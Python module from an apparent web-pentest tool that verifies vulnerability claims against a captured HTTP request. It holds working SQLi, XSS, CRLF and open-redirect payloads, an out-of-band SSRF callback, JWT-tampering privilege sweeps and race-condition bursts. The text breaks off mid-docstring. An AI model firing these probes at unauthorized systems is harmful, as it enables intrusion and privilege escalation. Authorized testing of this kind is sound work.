"""Deterministic finding verification - c0mr4de's sharpest job.

Hand it a concrete request (a raw HTTP request from Burp, or url+param) and a
CLAIM, and it re-derives the HARD signal for that claim and returns a blunt
verdict: CONFIRMED only when a deterministic check proved it, UNCONFIRMED
otherwise. It never upgrades a claim it cannot reproduce, and a response code or
a reflection alone is never a confirmation.

The verdict is decided by CODE on measured signals, not by any language model -
that is what makes it trustworthy on a weak local model. It reuses the proven
confirmation machinery the hunting tools already use:
  - _analyze / _confirm_time_sqli (webrecon): error / boolean / time SQLi with
    noise floors, and reflected-vs-executed XSS via a real browser.
  - interactsh OOB (oob): blind SSRF/RCE/XXE via a real server-side callback.
and adds what verification needs on top: targeted injection into any point of a
given request, a single-hop open-redirect check, a cross-account IDOR
differential, and JWT signature-verification testing.
CSRF is confirmed only by a browser-faithful cross-site replay whose state change
is read back (the marker absent before, present after).
"""
from __future__ import annotations

import json
import re
import secrets
import time
import urllib.parse
from dataclasses import dataclass, field

import httpx


# These are imported LAZILY (inside thin wrappers) to avoid a circular import:
# c0mr4de.tools.__init__ registers the verify_finding tool, which imports this
# module, so this module must not import c0mr4de.tools at load time. At call time
# everything is fully initialized.
def _request(*args, **kwargs):
    from c0mr4de.tools.web import _request as fn
    return fn(*args, **kwargs)


def _scope_auth(*args, **kwargs):
    from c0mr4de.tools.web import _scope_auth as fn
    return fn(*args, **kwargs)


def _analyze(*args, **kwargs):
    from c0mr4de.tools.webrecon import _analyze as fn
    return fn(*args, **kwargs)


CLAIMS = ("auto", "sqli", "xss", "ssrf", "open_redirect", "idor", "jwt", "race_condition", "business_logic",
          "csrf", "path_traversal", "crlf")

# --- verdict ----------------------------------------------------------------


@dataclass
class Verdict:
    verdict: str                       # CONFIRMED | UNCONFIRMED | INCONCLUSIVE | ERROR
    claim: str
    technique: str = ""
    evidence: list[str] = field(default_factory=list)
    reproduction: str = ""
    detail: str = ""
    cwe: list[str] = field(default_factory=list)   # "CWE-n" IDs the claim proves (from cwe_index.yaml)
    verification_id: str = ""          # set only on a CONFIRMED verdict that verify() put on record

    def __post_init__(self) -> None:
        # Lazy import, like the rest of this module. An explicit cwe is normalized
        # and kept; otherwise it is derived from the claim. Never raises.
        try:
            from c0mr4de import cwe as _cwe
            explicit = _cwe.coerce(self.cwe)
            self.cwe = explicit or _cwe.for_verdict(self.claim, self.technique)
        except Exception:  # noqa: BLE001 - a verifier must never crash on its CWE
            self.cwe = []

    def to_dict(self) -> dict:
        return {"verdict": self.verdict, "claim": self.claim, "technique": self.technique,
                "evidence": self.evidence, "reproduction": self.reproduction, "detail": self.detail,
                "cwe": list(self.cwe), "verification_id": self.verification_id}

    def to_text(self) -> str:
        icon = {"CONFIRMED": "[CONFIRMED]", "UNCONFIRMED": "[UNCONFIRMED]",
                "INCONCLUSIVE": "[INCONCLUSIVE]", "ERROR": "[ERROR]"}.get(self.verdict, "[?]")
        out = [f"{icon} claim: {self.claim}" + (f"  technique: {self.technique}" if self.technique else "")]
        if self.cwe:   # its own line: the header line is aggregate.finding_key's identity
            out.append("cwe: " + ", ".join(self.cwe))
        if self.verification_id:
            out.append(f"verification_id: {self.verification_id}")
        if self.detail:
            out.append(self.detail)
        if self.evidence:
            out.append("evidence:")
            out += [f"  - {e}" for e in self.evidence]
        if self.reproduction:
            out.append("reproduce:\n" + self.reproduction)
        if self.verdict != "CONFIRMED":
            out.append("NOTE: not confirmed - do NOT report this as a vulnerability on this evidence alone.")
        return "\n".join(out)


# --- request parsing + injection -------------------------------------------


def parse_http_request(raw: str, base_scheme: str = "https") -> dict:
    """Parse a raw HTTP request (Burp 'Copy to file' style) into
    {method, url, headers, body}. The path may be absolute or combined with the
    Host header. Raises ValueError on anything it cannot turn into a real URL."""
    text = (raw or "").replace("\r\n", "\n").strip("\n")
    if not text:
        raise ValueError("empty request")
    lines = text.split("\n")
    first = lines[0].split()
    if len(first) < 2:
        raise ValueError("first line must be: METHOD PATH [HTTP/1.1]")
    import re
    method, target = first[0].upper(), first[1]
    headers: dict[str, str] = {}
    pseudo: dict[str, str] = {}   # HTTP/2 :authority / :path / :scheme (Burp's default copy)
    header_re = re.compile(r"^[!#$%&'*+\-.^_`|~0-9A-Za-z]+:")  # RFC token followed by a colon
    i = 1
    while i < len(lines):
        ln = lines[i]
        if ln.strip() == "":                         # blank line: headers end, body follows
            i += 1
            break
        if ln.startswith(":"):                        # HTTP/2 pseudo-header, e.g. ":authority: host"
            name, _, val = ln[1:].partition(":")
            pseudo[name.strip().lower()] = val.strip()
            i += 1
            continue
        if not header_re.match(ln):                   # not a well-formed header -> body starts here
            break                                     # (handles a request with no blank line before the body)
        k, _, v = ln.partition(":")
        headers[k.strip()] = v.strip()
        i += 1
    body = "\n".join(lines[i:]).strip("\n")
    if target.startswith(("http://", "https://")):
        url = target
    else:
        host = headers.get("Host") or headers.get("host") or pseudo.get("authority")
        if not host:
            raise ValueError("relative path but no Host header (or :authority) - cannot build a URL")
        path = target if target not in ("", "*") else pseudo.get("path", "/")
        url = f"{base_scheme}://{host}{path}"
    return {"method": method, "url": url, "headers": headers, "body": body}


def _fwd_headers(headers: dict) -> dict:
    """Headers safe to forward: httpx manages Host/Content-Length itself, and a
    stale one causes mismatches."""
    return {k: v for k, v in (headers or {}).items() if k.lower() not in ("host", "content-length")}


def _is_json_body(body: str) -> bool:
    try:
        return isinstance(json.loads(body), dict)
    except Exception:  # noqa: BLE001
        return False


def _locate(request: dict, point: str) -> tuple[str, str]:
    """Resolve where a named injection point lives. Explicit prefixes
    (query:/body:/json:/header:) win; otherwise auto-detect across query, body
    (form or JSON), then headers. Returns (kind, name)."""
    url, headers, body = request["url"], request["headers"], request["body"]
    for pre, kind in (("query:", "query"), ("body:", "body"), ("json:", "json"), ("header:", "header")):
        if point.startswith(pre):
            return kind, point[len(pre):]
    name = point
    if name in urllib.parse.parse_qs(urllib.parse.urlparse(url).query, keep_blank_values=True):
        return "query", name
    if body and _is_json_body(body) and name in json.loads(body):
        return "json", name
    if body and name in urllib.parse.parse_qs(body, keep_blank_values=True):
        return "body", name
    if any(k.lower() == name.lower() for k in headers):
        return "header", name
    raise ValueError(f"injection point '{name}' not found in the request's query, body, or headers")


def _builder(request: dict, kind: str, name: str, requester=_request):
    """Return (raw_send, exec_url, orig): raw_send(value) -> httpx.Response with
    `value` placed at the located point, exec_url(value) -> a loadable URL (only
    for a GET query point, else None), and the point's original value."""
    method, url = request["method"], request["url"]
    fwd, body = _fwd_headers(request["headers"]), request["body"]

    if kind == "query":
        p = urllib.parse.urlparse(url)
        q = urllib.parse.parse_qs(p.query, keep_blank_values=True)
        orig = q.get(name, [""])[0]

        def build(val, _q=q, _p=p):
            qq = {k: v[:] for k, v in _q.items()}
            qq[name] = [val]
            return _p._replace(query=urllib.parse.urlencode(qq, doseq=True)).geturl()

        def raw_send(val):
            return requester(build(val), method, dict(fwd), body)
        exec_url = (lambda val: build(val)) if method == "GET" else None
        return raw_send, exec_url, orig

    if kind == "body":
        q = urllib.parse.parse_qs(body, keep_blank_values=True)
        orig = q.get(name, [""])[0]

        def raw_send(val, _q=q):
            qq = {k: v[:] for k, v in _q.items()}
            qq[name] = [val]
            h = dict(fwd)
            h.setdefault("Content-Type", "application/x-www-form-urlencoded")
            return requester(url, method, h, urllib.parse.urlencode(qq, doseq=True))
        return raw_send, None, orig

    if kind == "json":
        obj = json.loads(body)
        if not isinstance(obj, dict):
            raise ValueError("request body is not a JSON object - cannot target a json param")
        orig = obj.get(name, "")

        def raw_send(val, _obj=obj):
            o = dict(_obj)
            o[name] = val
            h = dict(fwd)
            h.setdefault("Content-Type", "application/json")
            return requester(url, method, h, json.dumps(o))
        return raw_send, None, str(orig)

    # header
    orig = next((v for k, v in request["headers"].items() if k.lower() == name.lower()), "")

    def raw_send(val):
        h = {k: v for k, v in fwd.items() if k.lower() != name.lower()}
        h[name] = val
        return requester(url, method, h, body)
    return raw_send, None, orig


# --- curl reproduction ------------------------------------------------------


def _curl(method: str, url: str, headers: dict, body: str = "") -> str:
    import shlex
    parts = [f"curl -i -s -X {method} {shlex.quote(url)}"]
    for k, v in _fwd_headers(headers).items():
        parts.append(f"-H {shlex.quote(f'{k}: {v}')}")
    if body:
        parts.append(f"--data {shlex.quote(body)}")
    return "  \\\n    ".join(parts)


# --- confirmation classification -------------------------------------------


def _confirmed_class(note: str) -> str | None:
    """Map an _analyze note to the vuln class it DETERMINISTICALLY confirms, or
    None if it is only a lead (e.g. reflected-but-not-executed XSS)."""
    low = note.lower()
    if "xss confirmed" in low:
        return "xss"
    if "sqli" in low and ("confirmed" in low or "db error on a single-quote" in low
                          or "materially different" in low):
        return "sqli"
    return None


_SQLI_REPRO_PAYLOAD = "' OR SLEEP(5)-- -"
_XSS_REPRO_PAYLOAD = '"><img src=x onerror=alert(1)>'


# --- individual verifiers ---------------------------------------------------


def _verify_injection(request: dict, point: str, claim: str) -> Verdict:
    """SQLi / XSS, reusing the proven _analyze engine on one targeted point."""
    kind, name = _locate(request, point)
    raw_send, exec_url, orig = _builder(request, kind, name)

    def send(val):
        r = raw_send(val)
        return r.status_code, r.text
    try:
        rb = raw_send(orig)
    except httpx.HTTPError as exc:
        return Verdict("ERROR", claim, detail=f"baseline request failed: {exc}")
    # A 404/410 baseline means the request target does not exist; testing it risks a
    # phantom signal (latency jitter on a dead page) - exactly the false "CONFIRMED"
    # webrecon's own crawler guards against. Refuse to confirm anything here.
    if rb.status_code in (404, 410):
        return Verdict("UNCONFIRMED", claim,
                       evidence=[f"baseline endpoint returned HTTP {rb.status_code}"],
                       detail=f"The request target returned HTTP {rb.status_code} (does not exist), so no "
                              f"signal can be confirmed here - length or timing variation is not evidence.")
    base_body, base_len = rb.text, len(rb.text)
    ctype = rb.headers.get("content-type", "")
    notes = _analyze(send, base_body, base_len, orig, exec_url=exec_url, content_type=ctype)

    confirmed = {c for n in notes if (c := _confirmed_class(n))}
    want = claim if claim in ("sqli", "xss") else None
    hit = (want in confirmed) if want else bool(confirmed)
    confirming = [n for n in notes if _confirmed_class(n) and (not want or _confirmed_class(n) == want)]
    leads = [n for n in notes if not _confirmed_class(n)]
    other = [n for n in notes if _confirmed_class(n) and want and _confirmed_class(n) != want]

    if hit:
        cls = want or next(iter(confirmed))
        payload = _XSS_REPRO_PAYLOAD if cls == "xss" else _SQLI_REPRO_PAYLOAD
        return Verdict(
            "CONFIRMED", claim or cls, technique=cls,
            evidence=confirming + ([f"(other signals: {'; '.join(leads)})"] if leads else []),
            reproduction=_repro_for(request, kind, name, payload),
            detail=f"Deterministically confirmed {cls.upper()} at {kind} param '{name}'.",
        )
    detail = (f"No deterministic {claim} signal at {kind} param '{name}'."
              if want else f"No deterministic SQLi/XSS signal at {kind} param '{name}'.")
    if other:   # claimed sqli but XSS (or vice-versa) WAS confirmed - do not silently drop it
        detail += " NOTE: a DIFFERENT vuln class was confirmed here: " + "; ".join(other)
    return Verdict("UNCONFIRMED", claim, evidence=leads + other, detail=detail)


def _repro_for(request: dict, kind: str, name: str, payload: str) -> str:
    """Build a curl that injects `payload` at the located point."""
    method, url = request["method"], request["url"]
    headers, body = request["headers"], request["body"]
    if kind == "query":
        p = urllib.parse.urlparse(url)
        q = urllib.parse.parse_qs(p.query, keep_blank_values=True)
        q[name] = [payload]
        url = p._replace(query=urllib.parse.urlencode(q, doseq=True)).geturl()
        return _curl(method, url, headers, body)
    if kind == "body":
        q = urllib.parse.parse_qs(body, keep_blank_values=True)
        q[name] = [payload]
        return _curl(method, url, {**headers, "Content-Type": "application/x-www-form-urlencoded"},
                     urllib.parse.urlencode(q, doseq=True))
    if kind == "json":
        obj = json.loads(body)
        if isinstance(obj, dict):
            obj[name] = payload
            return _curl(method, url, {**headers, "Content-Type": "application/json"}, json.dumps(obj))
        return _curl(method, url, headers, body)
    hdrs = dict(headers)
    hdrs[name] = payload
    return _curl(method, url, hdrs, body)


def _no_follow(url, method, hdrs, body=""):
    """One hop only, so the server's own Location and headers stay visible and nothing leaves the scope."""
    from c0mr4de import scope
    scope.require(url)
    req_hdrs, _ = _scope_auth(url, dict(hdrs or {}))
    return httpx.request(method.upper(), url, headers=req_hdrs, content=body or None,
                         timeout=20, follow_redirects=False)


def _verify_crlf(request: dict, point: str) -> Verdict:
    """CRLF / response-header injection. Adds a harmless header with a random name and value and confirms
    only if the server sends it back as a real, separate response header. The same text showing up in the
    body or inside another header's value is not enough. point='path' tests the URL path itself."""
    if point == "path":
        root = urllib.parse.urlparse(request["url"])._replace(params="", query="", fragment="")
        folder = root.path.rsplit("/", 1)[0] + "/"

        def url_for(text):
            return root._replace(path=folder + urllib.parse.quote(text, safe="")).geturl()

        def raw_send(text):
            return _no_follow(url_for(text), request["method"], _fwd_headers(request["headers"]), request["body"])

        def repro(text):
            return _curl(request["method"], url_for(text), request["headers"], request["body"])
        where, orig = "the URL path", ""
    else:
        kind, name = _locate(request, point)
        if kind == "header":
            raise ValueError("crlf needs a query, body or json param, or point='path'")
        raw_send, _, orig = _builder(request, kind, name, requester=_no_follow)

        def repro(text):
            return _repro_for(request, kind, name, text)
        where = f"{kind} param '{name}'"

    answered = False
    # U+560A/U+560D become LF/CR on servers that cut characters down to one byte
    for label, brk in (("CR LF", "\r\n"), ("LF only", "\n"), ("unicode CR LF", "\u560d\u560a")):
        header, value = f"X-C0mr4de-{secrets.token_hex(4)}", secrets.token_hex(8)
        payload = f"{orig}{brk}{header}: {value}"
        try:
            r = raw_send(payload)
        except httpx.HTTPError:
            continue
        answered = True
        if r.headers.get(header, "").strip() == value:
            return Verdict(
                "CONFIRMED", "crlf", technique=f"response header injection ({label})",
                evidence=[f"injected {label} + '{header}: {value}' into {where}",
                          f"HTTP {r.status_code} came back with the separate response header '{header}: {value}'"],
                reproduction=repro(payload),
                detail=f"Confirmed CRLF injection at {where}: an attacker controls response headers, "
                       "so a crafted link can for example set cookies in the victim's browser.")
    if not answered:
        return Verdict("INCONCLUSIVE", "crlf", detail=f"The server never answered a request with a line break in {where}.")
    return Verdict("UNCONFIRMED", "crlf",
                   detail=f"No injected response header came back from {where} (line breaks were encoded, removed or refused).")


def _verify_open_redirect(request: dict, point: str) -> Verdict:
    """Single-hop check: inject an attacker-controlled external URL and confirm
    only if the response redirects (3xx Location, or a meta/JS refresh) to THAT
    external host. Following is disabled so the off-host Location is observable
    and scope-safe."""
    kind, name = _locate(request, point)

    raw_send, _, orig = _builder(request, kind, name, requester=_no_follow)
    sentinel = "c0mr4de-redirect.example.net"
    payloads = [f"https://{sentinel}/", f"//{sentinel}/", f"https:/{sentinel}/", f"/\\{sentinel}/"]
    for pl in payloads:
        try:
            r = raw_send(pl)
        except httpx.HTTPError:
            continue
        # Require an ACTUAL redirect status - a merely reflected Location on a 200 is not
        # a redirect. Then resolve Location against the request URL the way a browser does,
        # so a scheme-less relative path ("/dash") is correctly seen as on-host, not coerced
        # into a phantom external host.
        if not (300 <= r.status_code < 400):
            continue
        loc = r.headers.get("location", "")
        if not loc:
            continue
        resolved = urllib.parse.urljoin(request["url"], loc)
        if urllib.parse.urlparse(resolved).hostname == sentinel:
            return Verdict(
                "CONFIRMED", "open_redirect", technique="external Location redirect",
                evidence=[f"payload {pl!r} -> HTTP {r.status_code}, Location: {loc}",
                          f"resolves to the attacker-controlled host '{sentinel}' ({resolved})"],
                reproduction=_repro_for(request, kind, name, payloads[0]),
                detail=f"Confirmed open redirect at {kind} param '{name}'.")
    return Verdict("UNCONFIRMED", "open_redirect",
                   detail=f"No off-host 3xx redirect from {kind} param '{name}' "
                          f"(Location stayed on-host, was absent, or the status was not a redirect).")


def _verify_oob(request: dict, point: str, kind_claim: str = "ssrf", wait: float = 20.0) -> Verdict:
    """Blind SSRF/RCE/XXE via a real interactsh callback. CONFIRMED only if the
    target's server calls back to our unique OOB domain after we inject it."""
    from c0mr4de.tools import oob
    start = oob.oob_start()
    domain = oob._state.get("domain")
    if not domain:
        return Verdict("INCONCLUSIVE", kind_claim, technique="OOB",
                       detail="OOB client unavailable (interactsh not installed/reachable), "
                              "so a blind callback cannot be tested here. " + start)
    before = len(oob._state.get("interactions", []))
    kind, name = _locate(request, point)
    raw_send, _, _ = _builder(request, kind, name)
    payload = f"http://{domain}/c0mr4de"
    try:
        raw_send(payload)
    except (httpx.HTTPError, PermissionError) as exc:
        return Verdict("ERROR", kind_claim, detail=f"could not send OOB payload: {exc}")
    deadline = time.time() + wait
    while time.time() < deadline:
        if len(oob._state.get("interactions", [])) > before:
            hits = oob._state["interactions"][before:]
            protos = ", ".join(sorted({h.get("protocol", "?").upper() for h in hits}))
            srcs = ", ".join(sorted({h.get("source", "?") for h in hits}))
            return Verdict(
                "CONFIRMED", kind_claim, technique="out-of-band callback",
                evidence=[f"injected {payload} into {kind} param '{name}'",
                          f"{len(hits)} callback(s) to {domain} ({protos}) from {srcs}"],
                reproduction=_repro_for(request, kind, name, payload),
                detail=f"Confirmed blind {kind_claim} - the target's server called back out-of-band.")
        time.sleep(1.0)
    return Verdict("UNCONFIRMED", kind_claim, technique="OOB",
                   detail=f"No callback to {domain} within {wait:.0f}s after injecting it into "
                          f"'{name}'. Not confirmed (the server may not be reachable outbound, or not vulnerable).")


def _record_like(status: int, body: str) -> bool:
    """A 2xx response that looks like actual object data, not a login/error/empty
    page. For JSON, requires a non-empty payload (so {}, [], null, "" do not count)."""
    if not (200 <= status < 300):
        return False
    body = body or ""
    if len(body) < 8:
        return False
    low = body.lower()
    deny = ("sign in", "log in", "login", "unauthorized", "access denied", "forbidden",
            "not found", "error", "please authenticate")
    if any(d in low for d in deny):
        return False
    stripped = body.strip()
    if stripped[:1] in ("{", "["):   # JSON must actually carry data
        try:
            if not json.loads(stripped):   # {}, [], 0, "", null -> no record
                return False
        except Exception:  # noqa: BLE001
            pass
    return True


def _verify_access_control(request: dict, control_request: dict | None, victim_marker: str = "") -> Verdict:
    """IDOR / BOLA. 'Two different 200s' is NEVER proof on its own: volatile content
    (timestamps, CSRF tokens, view counters) or simply a second object of your own
    makes bodies differ. A real confirmation needs POSITIVE evidence that you reached
    ANOTHER user's data:
      - victim_marker: the victim's own datum (email/id/username) that MUST appear in
        the TARGET body and MUST NOT appear in your own CONTROL body, or
      - (weaker) differing record-like bodies, reported as a LEAD (INCONCLUSIVE), never
        as CONFIRMED.
    """
    try:
        tr = _request(request["url"], request["method"], _fwd_headers(request["headers"]), request["body"])
    except (httpx.HTTPError, PermissionError) as exc:
        return Verdict("ERROR", "idor", detail=f"target request failed: {exc}")
    if not _record_like(tr.status_code, tr.text):
        return Verdict("UNCONFIRMED", "idor", technique="object access",
                       evidence=[f"target returned HTTP {tr.status_code}, {len(tr.text)} bytes (not record-like data)"],
                       detail="The targeted object was not accessible (error / empty / denied), so there is no IDOR to confirm.")
    cr = None
    if control_request is not None:
        try:
            cr = _request(control_request["url"], control_request["method"],
                          _fwd_headers(control_request["headers"]), control_request["body"])
        except (httpx.HTTPError, PermissionError) as exc:
            return Verdict("ERROR", "idor", detail=f"control request failed: {exc}")

    repro = _curl(request["method"], request["url"], request["headers"], request["body"])

    # STRONGEST signal: the victim's own identifying datum comes back to your session.
    if victim_marker:
        in_target = victim_marker in tr.text
        if cr is not None:
            if in_target and victim_marker not in cr.text:
                return Verdict("CONFIRMED", "idor", technique="victim-marker differential",
                               evidence=[f"victim marker {victim_marker!r} is PRESENT in the target response "
                                         f"(HTTP {tr.status_code}) and ABSENT from your own control response",
                                         "your session read data belonging to the other user"],
                               reproduction=repro,
                               detail="Confirmed IDOR/BOLA: the victim's own identifying data is returned to your session.")
            if in_target:
                return Verdict("INCONCLUSIVE", "idor",
                               evidence=[f"marker {victim_marker!r} appears in BOTH target and control"],
                               detail="The marker is not discriminating (it is in your own response too). "
                                      "Choose a marker unique to the victim's object.")
            return Verdict("UNCONFIRMED", "idor",
                           evidence=[f"marker {victim_marker!r} not found in the target response"],
                           detail="Your session did not receive the victim's identifying data - no cross-user access shown.")
        if in_target:
            return Verdict("CONFIRMED", "idor", technique="victim-marker present",
                           evidence=[f"victim marker {victim_marker!r} is present in the target response under your session"],
                           reproduction=repro,
                           detail="Confirmed IDOR/BOLA: the victim's identifying data is returned to your session. "
                                  "(Add a control request to also show it is absent from your own object.)")
        return Verdict("UNCONFIRMED", "idor",
                       evidence=[f"marker {victim_marker!r} not found in the target response"],
                       detail="The victim marker was not returned, so no cross-user access is shown.")

    # No marker: a differential is only a LEAD, never a confirmation.
    if cr is None:
        return Verdict("INCONCLUSIVE", "idor", technique="object access",
                       evidence=[f"target object returned HTTP {tr.status_code}, {len(tr.text)} bytes (record-like)"],
                       detail="The object is accessible under your session, but a lone 200 cannot prove it is another "
                              "user's object rather than your own. Provide a victim_marker (the victim's email/id that "
                              "should appear only in their record) and/or a control request to confirm.")
    if not _record_like(cr.status_code, cr.text):
        return Verdict("INCONCLUSIVE", "idor",
                       evidence=[f"control returned HTTP {cr.status_code} (not record-like)"],
                       detail="Control (your own object) did not return a record, so the differential is inconclusive.")
    if tr.text == cr.text:
        return Verdict("UNCONFIRMED", "idor", technique="object differential",
                       evidence=["target and control returned IDENTICAL bodies"],
                       detail="Both ids returned the same record - likely your own object or a shared resource, not an IDOR.")
    return Verdict("INCONCLUSIVE", "idor", technique="object differential",
                   evidence=[f"your object: HTTP {cr.status_code}, {len(cr.text)} bytes",
                             f"other object: HTTP {tr.status_code}, {len(tr.text)} bytes",
                             "bodies DIFFER, but differing is necessary-not-sufficient for cross-user access "
                             "(volatile fields or a second object of your own also differ)"],
                   detail="Accessible and different from your own object - a LEAD worth manual review, NOT confirmed. "
                          "Supply a victim_marker (the victim's unique datum) to turn this into a confirmation.")


def _find_jwt(request: dict) -> str | None:
    import re
    auth = next((v for k, v in request["headers"].items() if k.lower() == "authorization"), "")
    m = re.search(r"eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]*", auth)
    if m:
        return m.group(0)
    cookie = next((v for k, v in request["headers"].items() if k.lower() == "cookie"), "")
    m = re.search(r"eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]*", cookie)
    return m.group(0) if m else None


def _replace_token(request: dict, old: str, new: str) -> dict:
    r = {"method": request["method"], "url": request["url"], "body": request["body"],
         "headers": {k: v.replace(old, new) for k, v in request["headers"].items()}}
    return r


_JWT_PRIV_VALUES = ("Active", "active", "admin", "Admin", "premium", "Premium", "paid", "Paid",
                    "pro", "true", "1", "superuser", "staff")


def _verify_jwt(request: dict, field_name: str, value: str) -> Verdict:
    """Test whether the server actually verifies the JWT signature. Sends three
    variants and decides in code:
      - original token            -> must be accepted (2xx), else not a valid baseline
      - corrupted-signature token -> SHOULD be rejected (proves it checks the sig)
      - tampered-payload token (field changed, ORIGINAL signature kept)
    CONFIRMED when the tampered-payload token is ACCEPTED while the corrupted one
    is REJECTED - the server does not bind the signature to the payload."""
    from c0mr4de.tools.web import tamper_jwt
    token = _find_jwt(request)
    if not token:
        return Verdict("ERROR", "jwt", detail="no JWT found in Authorization header or Cookie.")

    def probe(req: dict):
        """Single no-follow request -> (status, body). No-follow is essential: a
        server that rejects a bad token with a 302 to /login must read as REJECTED,
        not as the 200 the login page would give if we followed the redirect."""
        from c0mr4de import scope
        url = req["url"]
        scope.require(url)
        hdrs, _ = _scope_auth(url, _fwd_headers(req["headers"]))
        r = httpx.request(req["method"].upper(), url, headers=hdrs, content=req["body"] or None,
                          timeout=20, follow_redirects=False)
        return r.status_code, r.text

    try:
        orig_status, _ = probe(request)
    except (httpx.HTTPError, PermissionError) as exc:
        return Verdict("ERROR", "jwt", detail=f"baseline request failed: {exc}")
    baseline_denied = not (200 <= orig_status < 300)
    parts = token.split(".")
    corrupt = f"{parts[0]}.{parts[1]}.{'A' * max(10, len(parts[2]) if len(parts) > 2 else 16)}"
    import re

    def make_tampered(v: str) -> str | None:
        out = tamper_jwt(token, field_name, v)
        if out.startswith("ERROR"):
            return None
        mm = re.search(r"eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]*", out)
        return mm.group(0) if mm else None

    tampered = make_tampered(value)
    if not tampered:
        out = tamper_jwt(token, field_name, value)
        return Verdict("ERROR", "jwt", detail=out[:300] if out.startswith("ERROR")
                       else "could not extract the tampered token from tamper_jwt output.")
    try:
        corrupt_status, _ = probe(_replace_token(request, token, corrupt))
        tampered_status, tampered_body = probe(_replace_token(request, token, tampered))
        if baseline_denied and field_name and not (200 <= tampered_status < 300):
            # The model often guesses the wrong privileged value (e.g. "Paid" when the
            # gate wants "Active"). Sweep a short list of common privileged values on
            # the SAME field; the decision below is unchanged and still code-measured.
            for cand in _JWT_PRIV_VALUES:
                if cand == value:
                    continue
                t = make_tampered(cand)
                if not t:
                    continue
                st, body = probe(_replace_token(request, token, t))
                if 200 <= st < 300:
                    value, tampered, tampered_status, tampered_body = cand, t, st, body
                    break
    except (httpx.HTTPError, PermissionError) as exc:
        return Verdict("ERROR", "jwt", detail=f"replay request failed: {exc}")

    def accepted(s):
        return 200 <= s < 300
    if baseline_denied:
        # Privilege-escalation shape: the genuine (unprivileged) token is DENIED,
        # yet the same token with only the payload changed and the ORIGINAL
        # signature kept is ACCEPTED with a real body. A server that verified the
        # signature would reject the tampered token outright - so the payload is
        # trusted without signature binding. This is the classic paywall/role bypass.
        if accepted(tampered_status) and _record_like(tampered_status, tampered_body) \
                and not accepted(corrupt_status):
            return Verdict(
                "CONFIRMED", "jwt", technique="signature not verified (privilege escalation)",
                evidence=[f"original token: HTTP {orig_status} (denied - unprivileged)",
                          f"corrupted-signature token: HTTP {corrupt_status} (not accepted)",
                          f"tampered payload ({field_name}={value}), original signature: HTTP {tampered_status}, "
                          f"real body (accepted - privilege gained)"],
                reproduction=_curl(request["method"], request["url"],
                                   _replace_token(request, token, tampered)["headers"], request["body"]),
                detail="Confirmed: changing only the JWT payload (signature not recomputed) turned a denied "
                       "request into an accepted one. The server trusts token claims without verifying the signature.")
        return Verdict("INCONCLUSIVE", "jwt",
                       evidence=[f"original token gave HTTP {orig_status}",
                                 f"tampered token gave HTTP {tampered_status}"],
                       detail="The original token was not accepted and tampering did not unlock access.")
    # CONFIRMED needs: corrupt-sig REJECTED (proves the server checks sigs) AND the
    # tampered-payload token ACCEPTED with a REAL authenticated body (record-like, not a
    # 200 login/error page). no-follow makes a 302-to-login read as rejected.
    if (not accepted(corrupt_status) and accepted(tampered_status)
            and _record_like(tampered_status, tampered_body)):
        return Verdict(
            "CONFIRMED", "jwt", technique="signature not verified",
            evidence=[f"original token: HTTP {orig_status} (accepted)",
                      f"corrupted-signature token: HTTP {corrupt_status} (rejected - server does check the sig)",
                      f"tampered payload ({field_name}={value}), original signature: HTTP {tampered_status}, "
                      f"real authenticated body (accepted)"],
            reproduction=_curl(request["method"], request["url"],
                               _replace_token(request, token, tampered)["headers"], request["body"]),
            detail="Confirmed: the server accepts a token whose payload was changed but whose signature was "
                   "not recomputed. The signature is not bound to the payload - privilege/claim tampering is possible.")
    if accepted(corrupt_status):
        return Verdict("INCONCLUSIVE", "jwt",
                       evidence=[f"corrupted-signature token was also accepted (HTTP {corrupt_status})"],
                       detail="The endpoint accepts even a garbage signature, so it likely does not validate the "
                              "token at all (a different, possibly worse issue) rather than a payload-binding flaw.")
    return Verdict("UNCONFIRMED", "jwt", technique="signature verification",
                   evidence=[f"tampered-payload token was rejected or not served real content (HTTP {tampered_status})"],
                   detail="The server did not accept the token after its payload was changed - the signature IS "
                          "verified (or it answered with a redirect/login). No JWT tampering flaw on this field.")


def _verify_race_condition(request: dict, concurrency: int = 10, expected_max_success: int = 1) -> Verdict:
    """TOCTOU / race condition: fire `concurrency` copies of the SAME request at
    once and count how many look like a genuine success (per _record_like).
    CONFIRMED only when MORE requests succeeded than the stated business invariant
    allows (e.g. a one-time coupon redeemed 5 times, inventory of 3 oversold to 7).
    The proof is the overshoot count itself, not any single response - this is the
    one claim where concurrency IS the signal. Kept to a modest default burst size
    (playbooks/race-conditions.md: 'enough to prove it, not to disrupt')."""
    from concurrent.futures import ThreadPoolExecutor
    fwd = _fwd_headers(request["headers"])
    method, url, body = request["method"], request["url"], request["body"]

    def fire(_):
        try:
            r = _request(url, method, dict(fwd), body)
            return r.status_code, r.text
        except httpx.HTTPError as exc:
            return None, str(exc)

    with ThreadPoolExecutor(max_workers=max(1, concurrency)) as ex:
        results = list(ex.map(fire, range(max(1, concurrency))))
    successes = [1 for status, text in results if status is not None and _record_like(status, text)]
    n, errors = len(successes), sum(1 for status, _ in results if status is None)
    repro = _curl(method, url, request["headers"], body)
    if n > expected_max_success:
        return Verdict(
            "CONFIRMED", "race_condition", technique="concurrent request burst",
            evidence=[f"fired {concurrency} concurrent identical requests ({errors} transport error(s))",
                      f"{n} returned a genuine success response (record-like, not denied/empty/error) - "
                      f"more than the expected max of {expected_max_success}"],
            reproduction=repro,
            detail=f"Confirmed TOCTOU/race condition: {n} of {concurrency} concurrent requests succeeded "
                   f"where only {expected_max_success} should have been possible. Check the resulting STATE "
                   f"(balance, stock, redemption count) to confirm real-world impact, not just the response count.")
    return Verdict("UNCONFIRMED", "race_condition",
                   evidence=[f"{n} of {concurrency} concurrent requests succeeded (expected max {expected_max_success})"],
                   detail="No overshoot observed - either the server serializes this action correctly, or "
                          "expected_max_success was set too high for what this endpoint should actually allow.")


def _verify_business_logic(request: dict, point: str, value: str) -> Verdict:
    """Client-trusted business parameter (price/quantity/discount/role/...): tamper
    `point` to `value` and check whether the server HONORS it - echoes/applies the
    tampered value - rather than rejecting it or recomputing it server-side. Modeled
    on _verify_jwt's accept/reject differential, but the signal here is inherently
    softer (there is no universal 'business invariant' signal the way there is a
